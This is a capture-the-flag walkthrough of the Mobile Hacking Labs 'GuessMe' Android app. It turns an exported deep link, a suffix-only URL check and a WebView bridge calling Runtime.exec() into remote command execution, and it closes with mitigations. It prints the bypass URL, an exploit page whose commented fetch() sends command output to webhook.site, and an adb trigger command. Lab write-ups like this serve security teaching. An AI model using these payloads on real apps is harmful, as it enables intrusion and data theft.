---
title: "GuessMe - Mobile Hacking Labs (Deep Link + WebView Bridge → RCE)"
published: 2026-02-07
description: "A full walkthrough of the Mobile Hacking Labs GuessMe challenge: a weak endsWith() URL check lets an attacker redirect an exported WebView to their own page, where an addJavascriptInterface bridge exposes a getTime() method that runs Runtime.exec() - turning a deep link into remote command execution."
tags: [android, mobile-hacking-lab, mhl, webview, javascript-bridge, deep-link, open-redirect, rce, reverse-engineering]
category: "mobile"
chain: ["Deep link mhl://mobilehackinglab/?url=…", "endsWith() check bypassed via ?test=mobilehackinglab.com", "attacker page in WebView", "AndroidBridge.getTime('cmd')", "Runtime.exec() → RCE"]
draft: false
---

## The challenge

GuessMe is a Mobile Hacking Labs challenge. The target app is `com.mobilehackinglab.guessme`, and the path runs from a **deep link**, through a weak URL check, into a **WebView JavaScript bridge** that exposes a method running `Runtime.exec()`. The goal is remote command execution: get the app to load our page and have it call the bridge to run a shell command.

Tools: **jadx-gui** for the static review, and **adb** to fire the deep link.

## The deep link

Open the APK in **jadx-gui** and start with the manifest. `WebviewActivity` is exported with a `BROWSABLE` intent filter - and whenever I see `BROWSABLE`, I assume a deep link I can reach from outside the app:

```xml
<activity android:name="com.mobilehackinglab.guessme.WebviewActivity" android:exported="true">
  <intent-filter>
    <action android:name="android.intent.action.VIEW"/>
    <category android:name="android.intent.category.DEFAULT"/>
    <category android:name="android.intent.category.BROWSABLE"/>
    <data android:scheme="mhl" android:host="mobilehackinglab"/>
  </intent-filter>
</activity>
```

So the activity listens for `mhl://mobilehackinglab`, reachable by any app or a browser navigation.

## The WebView and its bridge

Reading `WebviewActivity.onCreate()`, the WebView has JavaScript enabled and attaches a native bridge named `AndroidBridge`, then handles the incoming deep link:

```java
webSettings.setJavaScriptEnabled(true);
webView.addJavascriptInterface(new MyJavaScriptInterface(), "AndroidBridge");
loadAssetIndex();                 // file:///android_asset/index.html by default
handleDeepLink(getIntent());
```

The deep link handler validates the URL, then loads it:

```java
private boolean isValidDeepLink(Uri uri) {
    if ((!uri.getScheme().equals("mhl") && !uri.getScheme().equals("https")) ||
        !uri.getHost().equals("mobilehackinglab")) return false;
    String url = uri.getQueryParameter("url");
    return url != null && url.endsWith("mobilehackinglab.com");   // the weak check
}
private void loadDeepLink(Uri uri) {
    webView.loadUrl(String.valueOf(uri.getQueryParameter("url")));
}
```

If the URL does not pass, the app falls back to the bundled `file:///android_asset/index.html`.

## Bypassing the URL check (open redirect)

The validation is `url.endsWith("mobilehackinglab.com")` - it only checks the **suffix**, not the real host. That is trivially bypassed by putting the required string anywhere the parser accepts while still pointing the browser at our domain. An attacker URL whose **query string** ends in `mobilehackinglab.com` passes the check, yet the WebView navigates to the attacker host:

```text
https://mobilehackinglab/?url=https://attacker.example/poc.html?test=mobilehackinglab.com
```

The app sees a `url` parameter ending in `mobilehackinglab.com` and loads it; the browser resolves it to `attacker.example`. Now we control the page inside the bridge-enabled WebView.

## The RCE method

`MyJavaScriptInterface` exposes two methods, and one is a straight command runner:

```java
@JavascriptInterface
public void loadWebsite(String url) { webView.loadUrl(url); }

@JavascriptInterface
public String getTime(String Time) throws IOException {
    Process process = Runtime.getRuntime().exec(Time);     // runs whatever we pass
    // ... reads and returns the process output ...
}
```

`getTime()` passes its argument straight to `Runtime.getRuntime().exec()`. Since our page can call any bridge method, it can call `AndroidBridge.getTime('…')` with any command.

## The vulnerability

- **Exported deep link** - `mhl://mobilehackinglab` is reachable from outside the app.
- **Suffix-only URL check** - `endsWith("mobilehackinglab.com")` is an open redirect; an attacker URL passes while loading an attacker host.
- **Dangerous bridge method** - `getTime()` runs `Runtime.exec()` on its argument, callable from any loaded page.

Deep link → attacker page → `getTime(cmd)` is end-to-end RCE.

## Building the exploit

The page just calls the bridge the moment it loads and shows (or exfiltrates) the output:

```html
<html>
<body>
  <p id="result">Executing...</p>
  <script>
    var result = AndroidBridge.getTime("ls -al");
    document.getElementById('result').innerText = result;
    // or exfiltrate: fetch('https://webhook.site/<id>?o=' + encodeURIComponent(result));
  </script>
</body>
</html>
```

## Running it

Host the page (or point at a webhook capture), then fire the deep link. `adb` demonstrates it; a real attacker would deliver the link to the victim:

```bash
adb shell am start -n com.mobilehackinglab.guessme/com.mobilehackinglab.guessme.WebviewActivity \
  -d "https://mobilehackinglab/?url=https://webhook.site/<id>?test=mobilehackinglab.com"
```

The WebView loads our page, the script calls `AndroidBridge.getTime("ls -al")`, and `Runtime.exec()` runs the command in the app's context - command output comes back to the page (and to our webhook). Swapping `ls -al` for any command gives full RCE with the app's privileges.

## Mitigations

- **Validate the whole origin, not a suffix.** Parse the URL and check the exact host against an allow-list; `endsWith()` on the raw string is an open redirect.
- **Do not expose a command runner over a bridge.** A method that calls `Runtime.exec()` on attacker input should never exist, let alone be reachable from JavaScript.
- **Keep `addJavascriptInterface` off any WebView that can load external URLs**, and minimise what the bridge exposes.
- **Fail closed on invalid deep links** - loading the bundled asset is right, but the suffix check must be a real origin check first.
